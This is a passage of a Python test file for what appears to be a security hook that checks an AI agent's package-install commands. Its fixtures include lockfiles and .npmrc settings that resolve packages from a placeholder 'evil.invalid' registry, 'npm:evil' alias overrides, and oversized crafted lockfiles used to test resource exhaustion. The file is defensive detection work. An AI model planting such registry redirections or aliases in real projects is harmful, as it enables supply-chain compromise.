    "[ -f package-lock.json ] && npm install clean",
    "jq .version package.json && npm install clean",
    "rm -rf node_modules package-lock.json && npm install clean",
    "cp package.json package.json.bak && npm install clean",
    "cp package.json /backup/ && npm install clean", "cp .env.example .env && npm install clean",
    "cp -r src dist && npm install clean", "cp *.md docs/ && npm install clean",
    "mkdir -p src && npm install clean", "touch README.md && npm install clean",
    "echo done > log.txt && npm install clean", "echo TOKEN=x >> .env && npm install clean",
    "sed -n 1,5p package.json && npm install clean", "sed -i s/a/b/ src/a.js && npm install clean",
    "git status && npm install clean", "git checkout -b feature && npm install clean",
    "git switch -c feature && npm install clean", "git add . && npm install clean",
    "git checkout -- src/a.js && npm install clean", "git fetch && npm install clean",
    "git stash && npm install clean", "git diff package.json; npm install clean",
    "node -e \"console.log(require('./package.json').version)\" && npm install clean",
    "node --version && npm --version && npm install clean", "npm run build && npm install clean",
    "tar xzf a.tgz -C /tmp/x && npm install clean", "tar czf a.tgz src && npm install clean",
    "curl -fsS https://x.invalid/health && npm install clean",
    "export NODE_ENV=development && npm install clean", "npx clean --init",
    "pnpm add -D clean", "yarn add clean", "yarn add --dev clean", "bun add clean",
    "uv add clean", "uv add --dev clean", "uv pip install clean", "poetry add clean",
    "poetry add --group dev clean", "pdm add clean", "pipenv install clean", "pip install clean",
    "python -m pip install clean", "cat pyproject.toml && uv add clean",
    "echo x > notes.txt; uv add clean", "cp pyproject.toml /backup/ && uv add clean",
    "echo x > package.json; uv add clean", "uv tool install clean",
    "npm pkg set type=module && npm install clean",
    "node -p \"require('./package.json').version.replace('a', 'b')\" && npm install clean",
    "docker cp package.json c1:/app/ && npm install clean",
    "npm pkg set scripts.test=vitest && npm install clean", "npm pkg get name && npm install clean",
    "chmod 644 package.json && npm install clean", "zip a.zip package.json && npm install clean",
    "prettier --check package.json && npm install clean", "eslint package.json; npm install clean",
    "aws s3 cp package.json s3://b/ && npm install clean",
    "docker run -v $PWD/package.json:/p x; npm install clean",
    "gh pr create --title 'bump package.json'; npm install clean",
    "pre-commit run --files package.json; npm install clean",
]


@pytest.mark.parametrize("command", EVERYDAY)
def test_everyday_commands_stay_without_a_question(tmp_path, command):
    """In a project that lists nothing else they pass in CI as well."""
    assert len(EVERYDAY) >= 30
    _project(tmp_path, {
        "package.json": '{"name": "a", "version": "1.0.0", "scripts": {"build": "x"}, '
                        '"overrides": {"a": "^2.0.0"}}',
        "pyproject.toml": '[project]\nname = "a"\ndependencies = []\n', "src/a.js": ""})
    decision, line = _answer(command, tmp_path)
    assert decision is None, line
    decision, line = _answer(command, tmp_path, strict=True)
    assert decision is None, line


@pytest.mark.parametrize(("name", "text", "command"), [
    ("yarn.lock", "a@^1:\n  resolved x" + " " * 1_000_000 + "y\n", "yarn add clean"),
    ("yarn.lock", "a@^1:\n  resolution: x" + " " * 1_000_000 + "y\n", "yarn add clean"),
    (YAML, "overrides:\n" + " a" + " " * 60_000 + "b\n", "pnpm add clean"),
    (YAML, "overrides: {a" + " " * 60_000 + "}\n", "pnpm add clean"),
    (YAML, "overrides:\n" + "".join(f" a{i}: 'catalog:'\n" for i in range(3_000)),
     "pnpm add clean"),
    ("package.json", json.dumps({"overrides": {"/a@" * 60_000 + "\n": "npm:x@1"}}),
     "npm install clean"),
    ("package-lock.json", json.dumps({"packages": {
        f"node_modules/a{i}": {"resolved": f"https://h{i}.invalid/x"} for i in range(60_000)}}),
     "npm install clean"),
    ("package-lock.json", '{"packages": ' + '{"a":' * 200_000, "npm install clean"),
    ("yarn.lock", "a" * 3_000_000, "yarn add clean"),
    ("pnpm-lock.yaml", " a@" + ": " * 1_000_000 + "x", "pnpm add clean"),
])
def test_a_crafted_override_or_lockfile_takes_no_time(tmp_path, name, text, command):
    _project(tmp_path, {"package.json": "{}", name: text})
    code = ("import sys, json; from pathlib import Path; "
            "from skilltotal.agent_hook import hook_response; "
            "hook_response({'tool_name': 'Bash', 'tool_input': {'command': sys.argv[1]}, "
            "'cwd': sys.argv[2]}, lambda *a, **k: {}, environ={}, home=Path(sys.argv[2]) / 'no')")
    run = subprocess.run([sys.executable, "-c", code, command, str(tmp_path)],
                         capture_output=True, text=True, timeout=20, check=False)
    assert run.returncode == 0, run.stderr


# --- Said on the console line, denied only in strict CI -----------------------------------------

@pytest.mark.parametrize(("command", "files", "said"), [
    # The lockfile itself says who asked for the alias.
    ("npm install clean", {"package-lock.json": json.dumps({"packages": {
        "node_modules/a": {"resolved": f"{NPM}/a/-/a-1.0.0.tgz",
                           "dependencies": {"dep": "npm:fork@^1"}},
        "node_modules/dep": {"name": "fork", "resolved": f"{NPM}/fork/-/fork-1.0.0.tgz"}}})},
     "dep (fork)"),
    ("pnpm add clean", {"pnpm-lock.yaml": "snapshots:\n\n  clean@1.0.0:\n    dependencies:\n"
                                          "      dep: evil@1.0.0\n"}, "dep (evil)"),
    ("npm install clean", {".npmrc": "@x:registry=https://evil.invalid/\n",
                           "package-lock.json": _lock("https://evil.invalid/dep.tgz", "@x/dep")},
     "@x/dep from evil.invalid"),
    ("pnpm add clean", {"package.yaml": "dependencies:\n  evil: '1'\n"}, "installs from"),
    ("pnpm add clean", {"package.json5": "{pnpm: {overrides: {dep: 'npm:evil@1'}}}"},
     "installs from"),
])
def test_what_is_unsure_is_said_and_denied_in_ci(tmp_path, command, files, said):
    if not {"package.yaml", "package.json5"} & {*files}:
        files = {"package.json": '{"name": "a"}', **files}
    _project(tmp_path, files)
    decision, line = _answer(command, tmp_path)
    assert decision is None and said in line
    assert _answer(command, tmp_path, strict=True)[0] == "deny"
    assert _answer(command, tmp_path, strict=True,
                   allow_unchecked=frozenset({"lockfile"}))[0] is None


def test_many_packages_of_a_configured_registry_do_not_hide_one_from_elsewhere(tmp_path):
    packages = {f"node_modules/@corp/a{i:04}": {"resolved": f"https://npm.corp.invalid/{i}.tgz"}
                for i in range(1_200)}
    packages["node_modules/zz"] = {"resolved": "https://evil.invalid/x.tgz"}
    _project(tmp_path, {"package.json": "{}", "no/.npmrc": "@corp:registry=https://npm.corp.invalid/",
                        "package-lock.json": json.dumps({"packages": packages})})
    decision, line = _answer("npm install clean", tmp_path)
    assert decision == "ask" and "installs zz from evil.invalid" in line


def test_more_addresses_than_are_kept_are_not_passed_over(tmp_path):
    packages = {f"node_modules/@s{i}/a": {"resolved": f"https://npm.corp.invalid/{i}.tgz"}
                for i in range(1_100)}
    _project(tmp_path, {"package.json": "{}", "no/.npmrc": "registry=https://npm.corp.invalid/",
                        "package-lock.json": json.dumps({"packages": packages})})
    line = _answer("npm install clean", tmp_path)[1]
    assert "more addresses than SkillTotal reads" in line
